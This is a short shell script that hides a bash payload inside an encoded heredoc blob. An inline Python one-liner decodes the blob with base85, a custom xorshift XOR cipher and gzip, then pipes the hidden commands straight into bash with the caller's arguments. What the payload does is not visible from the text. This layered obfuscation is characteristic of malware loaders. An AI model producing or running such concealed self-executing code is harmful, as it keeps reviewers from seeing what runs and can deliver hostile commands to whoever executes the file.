#!/bin/sh
exec python3 -c 'import base64,gzip,subprocess,sys;d=base64.b85decode("".join(sys.stdin.read().split()));s=2654435769;o=bytearray();[exec("global s;s^=s<<13;s&=4294967295;s^=s>>17;s^=s<<5;s&=4294967295;o.append(b^((s>>24)&255)^(i&255))") for i,b in enumerate(d)];sys.exit(subprocess.run(["bash","-s","--"]+sys.argv[1:],input=gzip.decompress(bytes(o))).returncode)' "$@" <<'X'
PHJ%i;zj9_qC=&miX_>33YpVEsMB3daYXT=wd%rlo#Z{s`9`&zu`Ovr@_MnooOI~pgj2p&Xk7n`iZMaeV55a%W#z?4eOa7Um;lqo
1m=&n)*MopHrjFD?m0Q+Tt8!tHmOF=j^ryUeL)f-=>qbyj&B$92RC3D(AvL+i#oS>&ujAk!+t_Mufo<VfPGe0#F{CavVP*7C_V?J
WW6>W=2zlDOlHVmcY=OLA$S|J3H?7zHZ#=t82tNCpXoon7a@Hxt89PoIS2!=g)x=<fZqS;Y2(95=Ts<l%$ARl9Q-@f<1L;9RrHES
AY@ebKgKyX@`;ZQ4LQQX6?+QjT3OK31zl5SCkxqbpH@Pukom`qK~3jdW^C6{F%hYQnuSzGqTkyh2ehVyKz*<nA4r7^ndIz~${)eu
7C1DgEKTO4Trf7Unq;5~w)B#_bOpF>kTNRXH##MLBLHL_6b-+a;G~n$|JS4EQxi^wSJLm+IwJpNFV@(mJFh$C_EGUnEe79j-9OjA
Vk=ViJ8={jN09f{Jpwc+Z=*~&-4L^E{x<L=dY(TXqVyEknnNnzTTnr#qwM>gDc(@X6EE#q?H&-FCS4x-)#|WCxR$BI@QjH2<UX6c
I%T#R{<K3M+Yh1PGKGNkPpVF<_vB&;&b;~R7RKruBSp~l&TcKDr0{ih!0!Ew%x-AD8m;u<Rp+sYdE%!LyB^B;*8}1LtdieE+4?N0
qur#R0fDBm6xW;QtQAW02Qc^H7#t@X5n=?zk}?;B9X#5_l|4#2ciyt|!PQ1059q}0PsvW=mGJ`=ub!yD$8ljqBfs7mRYeNS>A|$G
*sMwW^n0}L>)ilt^5-Z$)ch*|+3tK`_l+wWT7fGDUs}t2u0t1ab0E?X`2DcG5|q_hcws4iN&L!ilbnO3J4g5HuAk04b)M2B112b#
*Hyu<&HmSU#Q!X$Izv+X<__Q1LGECo%p}StgFLFDX)I(>7pw?|_hD@wI$5p(jc6m8<=Gs31dm!eyzugs(%-o&^n*Qe0%q2e<t($S
B8nfFSn6DG`|=c=z%wsk{g}|bdnPl-hZ&ftdW*WtPOPhO6p_(6JCLUG#?VrrYWg`5(N_jhoYlYldSeo9$Ln(Nec{PEn+LVycDPVM
aitWK`5^BV_nsJl6^i(JMCIXzI+-3E0tciVus-lv+Ob&&>0`W+LTx-Sws8PRno}&GrJ?Z?H@Kob5|N%@bC;2~V2yCpB*~VF5UbJ(
Bh=YIxi|irkXilu@(RDu)Shlu|2Z0(I3>PN$=9AyNv5zW_SV@W-<w(so-xot6ynhxam7B|=6`zYSL~tv+^tqMS69jOn*p*ozlttQ
N{jTAeWb*Q;NM5P4Pd})z4#E{Zbc9SOkI~y=`g1bZVd
X
